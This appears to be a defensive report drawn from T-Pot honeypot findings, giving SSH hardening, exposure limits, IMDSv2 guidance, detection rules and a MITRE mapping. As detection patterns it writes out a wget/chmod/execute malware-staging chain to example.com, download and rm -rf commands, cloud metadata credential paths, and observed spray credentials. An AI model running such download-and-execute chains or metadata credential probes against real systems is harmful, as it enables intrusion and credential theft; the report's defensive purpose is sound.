# Defensive Recommendations

## Overview

The T-Pot honeypot captured activity commonly seen against internet-facing systems, including brute-force login attempts, weak credential spraying, malware delivery, miner-related payloads, command execution, and cloud metadata probing.

The recommendations below translate those findings into practical defensive actions for production environments.

---

## Priority Recommendations

| Priority | Recommendation                                              | Purpose                                         |
| -------- | ----------------------------------------------------------- | ----------------------------------------------- |
| Critical | Disable password-based SSH authentication                   | Prevent brute-force compromise                  |
| Critical | Restrict administrative access to VPN, ZTNA, or trusted IPs | Remove management services from public exposure |
| Critical | Block high-risk services from the internet                  | Reduce attack surface                           |
| High     | Enforce cloud metadata protections such as IMDSv2           | Reduce risk of cloud credential theft           |
| High     | Monitor suspicious command chains                           | Detect malware staging and execution            |
| High     | Ingest malware hashes and IOCs into security tools          | Operationalize threat intelligence              |
| Medium   | Enrich source IPs with ASN, GeoIP, and reputation data      | Improve triage and threat hunting               |
| Medium   | Build detections for credential spraying                    | Detect early-stage compromise attempts          |

---

## 1. Disable Password-Based SSH Authentication

### Recommendation

Disable password authentication for SSH and require key-based authentication.

Recommended SSH settings:

```text
PasswordAuthentication no
PermitRootLogin no
PubkeyAuthentication yes
ChallengeResponseAuthentication no
UsePAM yes
```

### Why This Matters

The honeypot observed repeated SSH/Telnet brute-force attempts using weak, default, and service-account style credentials. Password-based SSH allows attackers to repeatedly guess credentials until they succeed.

### Expected Outcome

This control significantly reduces the effectiveness of brute-force and credential stuffing attacks.

---

## 2. Restrict Administrative Access

### Recommendation

Administrative services should not be directly exposed to the public internet.

Use one or more of the following:

* VPN access
* Zero Trust Network Access
* Bastion hosts
* Just-in-time access
* Trusted IP allowlists
* MFA-backed administrative workflows

### Services to Restrict

```text
SSH      22
Telnet   23
RDP      3389
SMB      445
MSSQL    1433
MySQL    3306
Postgres 5432
Redis    6379
Elastic  9200
```

### Why This Matters

The honeypot confirmed that exposed services are rapidly discovered and targeted by automated scanners. Restricting administrative access removes a major attack path.

---

## 3. Block High-Risk Services from the Public Internet

### Recommendation

Block unnecessary inbound access to services that should not be internet-facing.

At minimum, block public access to:

```text
Telnet
SMB
RDP
Databases
Redis
Elasticsearch
Internal admin panels
Cloud management interfaces
```

### Why This Matters

Many commodity attackers scan the internet for exposed services and attempt exploitation, brute-force authentication, or malware delivery.

### Expected Outcome

Reducing public exposure lowers the chance of unauthorized access, exploitation, and malware deployment.

---

## 4. Enforce Cloud Metadata Protections

### Recommendation

Harden access to cloud metadata services.

For AWS environments:

* Enforce IMDSv2.
* Disable metadata access where not required.
* Restrict metadata hop limit.
* Avoid overly permissive IAM instance profiles.
* Use least-privilege IAM roles.
* Monitor metadata endpoint access.

Metadata paths of concern:

```text
/latest/meta-data/
/latest/meta-data/iam/security-credentials/
/latest/meta-data/identity-credentials/
/metadata/instance
/computeMetadata/v1/
```

### Why This Matters

The honeypot observed metadata-style probing. In production, this could indicate attempts to steal temporary cloud credentials through SSRF, compromised workloads, or misconfigured applications.

### Detection Ideas

Alert on:

```text
Requests to 169.254.169.254
Requests containing /latest/meta-data/
Requests containing /computeMetadata/v1/
Web server processes accessing metadata endpoints
Container workloads querying instance metadata unexpectedly
Metadata access followed by suspicious cloud API activity
```

---

## 5. Detect Malware Staging and Execution Chains

### Recommendation

Create detections for command sequences commonly used to download, stage, and execute malware.

Common attacker pattern:

```bash
wget http://example.com/payload
chmod +x payload
./payload
```

Also monitor for:

```bash
curl -O
busybox wget
tftp
ftpget
chmod 777
chmod +x
sh payload.sh
./payload
rm -f
rm -rf
```

High-risk execution directories:

```text
/tmp
/var/tmp
/dev/shm
/data/local/tmp
```

### Why This Matters

The honeypot captured command activity involving payload staging, permission changes, miner execution attempts, and cleanup. These behaviors are common in Linux malware, botnets, and cryptominers.

### Detection Ideas

Alert when the following occur close together:

```text
wget OR curl OR tftp
AND chmod
AND execution from /tmp, /var/tmp, /dev/shm, or /data/local/tmp
```

---

## 6. Monitor for Cryptominer Activity

### Recommendation

Deploy detections for miner behavior on servers, containers, and cloud workloads.

Monitor for:

```text
High sustained CPU usage
Unknown ELF binaries
Execution from temporary directories
Connections to mining pools
Stratum protocol traffic
Suspicious process names
Unexpected chmod activity
Outbound connections from unusual processes
```

### Why This Matters

Several captured samples were associated with miner or coinminer behavior. Cryptominers can increase cloud costs, degrade system performance, and indicate broader compromise.

### Defensive Controls

* Alert on abnormal CPU usage.
* Monitor outbound connections to known mining pools.
* Block known mining domains.
* Detect binaries executing from temporary directories.
* Use EDR or workload security agents on cloud instances.

---

## 7. Ingest Honeypot IOCs into Security Tooling

### Recommendation

Operationalize high-confidence indicators from the honeypot.

Ingest the following into SIEM, EDR, firewall, WAF, and threat intelligence platforms:

```text
Malware hashes
Suspicious URLs
Cloud metadata probing paths
High-confidence attacker IPs
Known malicious command patterns
Credential spray usernames and passwords
```

### Why This Matters

Honeypot telemetry is most valuable when it improves detection and response across production systems.

### Recommended Destinations

| Tool Type             | Use Case                                               |
| --------------------- | ------------------------------------------------------ |
| SIEM                  | Correlation, alerting, threat hunting                  |
| EDR                   | Hash searches, file detections, endpoint investigation |
| Firewall              | Temporary blocking and rate limiting                   |
| WAF                   | Blocking suspicious HTTP paths                         |
| Cloud Security        | Metadata access monitoring                             |
| Threat Intel Platform | IOC enrichment and sharing                             |

---

## 8. Build Credential Attack Detections

### Recommendation

Create detections for brute-force attempts, password spraying, and use of default credentials.

Observed username patterns included:

```text
root
admin
anonymous
deploy
webuser
ftpuser
deployer
yealink
admin123
```

Observed password patterns included:

```text
123
123456
anonymous
anonymous@
deploy123
webuser
Aa@123456
admin123
```

### Detection Ideas

Alert on:

```text
Multiple failed logins from the same source IP
Multiple usernames attempted from one source IP
Same password attempted across multiple accounts
Login attempts against disabled or fake accounts
Successful login after repeated failures
Login attempts using default credentials
```

### Defensive Controls

* Enforce MFA.
* Use account lockout policies carefully.
* Detect impossible travel and unusual geolocation.
* Disable unused accounts.
* Remove default credentials.
* Monitor service accounts closely.

---

## 9. Use Deception Accounts and Canary Credentials

### Recommendation

Create fake accounts or canary credentials that should never be used legitimately.

Examples:

```text
admin-backup
svc-deploy
testadmin
legacyadmin
ftpuser
webuser
```

### Why This Matters

The honeypot showed attackers frequently target predictable usernames. If a fake account is ever used, it is a high-confidence signal of malicious activity.

### Detection Ideas

Alert immediately on:

```text
Any login attempt against a canary account
Any password reset attempt for a canary account
Any VPN, SSH, or SSO attempt using a fake user
Any cloud API activity tied to canary credentials
```

---

## 10. Monitor Suspicious HTTP Requests

### Recommendation

Monitor web logs for suspicious paths commonly associated with cloud credential theft, scanning, and exploit discovery.

Paths of interest:

```text
/latest/meta-data/
/latest/meta-data/iam/security-credentials/
/latest/meta-data/identity-credentials/
/metadata/instance
/computeMetadata/v1/
/.env
/.git/config
/wp-admin
/phpmyadmin
/server-status
```

### Why This Matters

The honeypot observed metadata probing and suspicious HTTP requests. These requests may indicate SSRF testing, reconnaissance, exposed secrets discovery, or automated scanning.

### Defensive Controls

* Deploy WAF rules for suspicious paths.
* Alert on metadata endpoint strings in HTTP requests.
* Block access to sensitive dotfiles.
* Prevent public exposure of `.env`, `.git`, backups, and admin panels.
* Monitor web server logs for scanning spikes.

---

## 11. Enrich Source IPs Before Blocking

### Recommendation

Use source IPs as enrichment and short-term blocking indicators, not as sole attribution evidence.

Enrich source IPs with:

```text
ASN
GeoIP
Hosting provider
Reputation score
Known proxy/VPN/Tor status
Previous activity
Associated malware or URLs
```

### Why This Matters

Attacker source IPs often belong to VPS providers, proxies, Tor exits, botnets, or compromised hosts. IPs can change quickly and may not identify the real operator.

### Recommended Use

| Use Case             | Recommendation                                        |
| -------------------- | ----------------------------------------------------- |
| Immediate defense    | Temporary block or rate-limit high-confidence sources |
| Threat hunting       | Pivot on IPs across logs                              |
| Detection enrichment | Add ASN, country, and reputation context              |
| Attribution          | Do not rely on IP alone                               |

---

## 12. Improve Logging and Retention

### Recommendation

Ensure logs are centralized, searchable, and retained long enough for investigation.

Recommended logs:

```text
Authentication logs
SSH logs
Web access logs
WAF logs
Firewall logs
DNS logs
EDR telemetry
CloudTrail
VPC Flow Logs
GuardDuty findings
Container runtime logs
```

### Why This Matters

The honeypot was useful because telemetry was centralized and searchable in Elastic/Kibana. Production environments need the same visibility to detect and investigate attacks.

### Minimum Retention Recommendation

| Log Type                      | Recommended Retention |
| ----------------------------- | --------------------: |
| Authentication logs           |          180-365 days |
| CloudTrail / cloud audit logs |              365 days |
| EDR telemetry                 |           90-180 days |
| DNS logs                      |           90-180 days |
| Firewall logs                 |           90-180 days |
| Web logs                      |           90-180 days |

---

## 13. Map Findings to MITRE ATT&CK

| Observed Behavior                  | MITRE ATT&CK Technique               |
| ---------------------------------- | ------------------------------------ |
| SSH brute-force attempts           | T1110 - Brute Force                  |
| Use of weak or default credentials | T1078 - Valid Accounts               |
| System discovery commands          | T1082 - System Information Discovery |
| Process discovery commands         | T1057 - Process Discovery            |
| Payload download and staging       | T1105 - Ingress Tool Transfer        |
| Miner execution attempts           | T1496 - Resource Hijacking           |
| File cleanup commands              | T1070 - Indicator Removal            |
| Cloud metadata probing             | T1552 - Unsecured Credentials        |

### Why This Matters

Mapping findings to MITRE ATT&CK helps convert raw honeypot telemetry into detection engineering, threat hunting, and reporting artifacts.

---

## 14. Recommended Detection Rules

### SSH Brute Force

```text
Condition:
5 or more failed SSH login attempts from the same source IP within 5 minutes

Severity:
Medium

Escalate to High if:
- Attempt targets root or admin
- Source IP is known malicious
- Source IP belongs to suspicious VPS infrastructure
```

### Password Spray

```text
Condition:
Same password attempted against 5 or more usernames within 10 minutes

Severity:
High
```

### Successful Login After Failures

```text
Condition:
Successful login from a source IP after multiple failed login attempts

Severity:
Critical
```

### Suspicious Download and Execute

```text
Condition:
wget OR curl observed
AND chmod observed
AND execution from temporary directory observed
within 10 minutes

Severity:
Critical
```

### Metadata Endpoint Probing

```text
Condition:
HTTP request contains one of:
- /latest/meta-data/
- /latest/meta-data/iam/security-credentials/
- /computeMetadata/v1/
- /metadata/instance

Severity:
High
```

### Miner Behavior

```text
Condition:
Unknown binary executes from /tmp, /var/tmp, /dev/shm, or /data/local/tmp
AND sustained high CPU usage
OR outbound connection to known mining pool

Severity:
Critical
```

---

## 15. Recommended Hardening Checklist

### Internet Exposure

* [ ] Remove public SSH where possible.
* [ ] Disable Telnet.
* [ ] Block SMB from the internet.
* [ ] Restrict RDP to VPN or ZTNA.
* [ ] Remove public database exposure.
* [ ] Place admin panels behind authentication and access controls.

### Authentication

* [ ] Disable password-based SSH.
* [ ] Disable root login.
* [ ] Enforce MFA.
* [ ] Remove default credentials.
* [ ] Audit service accounts.
* [ ] Monitor failed login spikes.
* [ ] Alert on canary account usage.

### Cloud Security

* [ ] Enforce IMDSv2.
* [ ] Disable metadata access where unnecessary.
* [ ] Apply least-privilege IAM.
* [ ] Enable GuardDuty or equivalent.
* [ ] Enable CloudTrail.
* [ ] Enable VPC Flow Logs.
* [ ] Monitor unusual API calls.

### Malware Defense

* [ ] Monitor execution from temporary directories.
* [ ] Alert on suspicious download utilities.
* [ ] Block known malicious hashes.
* [ ] Monitor cryptominer indicators.
* [ ] Use EDR on cloud workloads.
* [ ] Restrict outbound traffic where possible.

### Detection Engineering

* [ ] Create brute-force detections.
* [ ] Create password spray detections.
* [ ] Create metadata probing detections.
* [ ] Create download-and-execute detections.
* [ ] Create miner behavior detections.
* [ ] Map detections to MITRE ATT&CK.
* [ ] Tune alerts using honeypot telemetry.

---

## Conclusion

The honeypot findings show that internet-facing systems are continuously targeted by automated scanners, brute-force tools, malware loaders, miners, and cloud credential discovery attempts.

The most important defensive actions are:

1. Remove direct public access to administrative services.
2. Disable password-based SSH authentication.
3. Block unnecessary high-risk services from the internet.
4. Enforce cloud metadata protections.
5. Monitor suspicious download, execution, and cleanup behavior.
6. Ingest high-confidence IOCs into production security tools.
7. Use honeypot telemetry to improve detection engineering.

These controls reduce the likelihood of unauthorized access, malware execution, cryptomining abuse, and cloud credential theft.
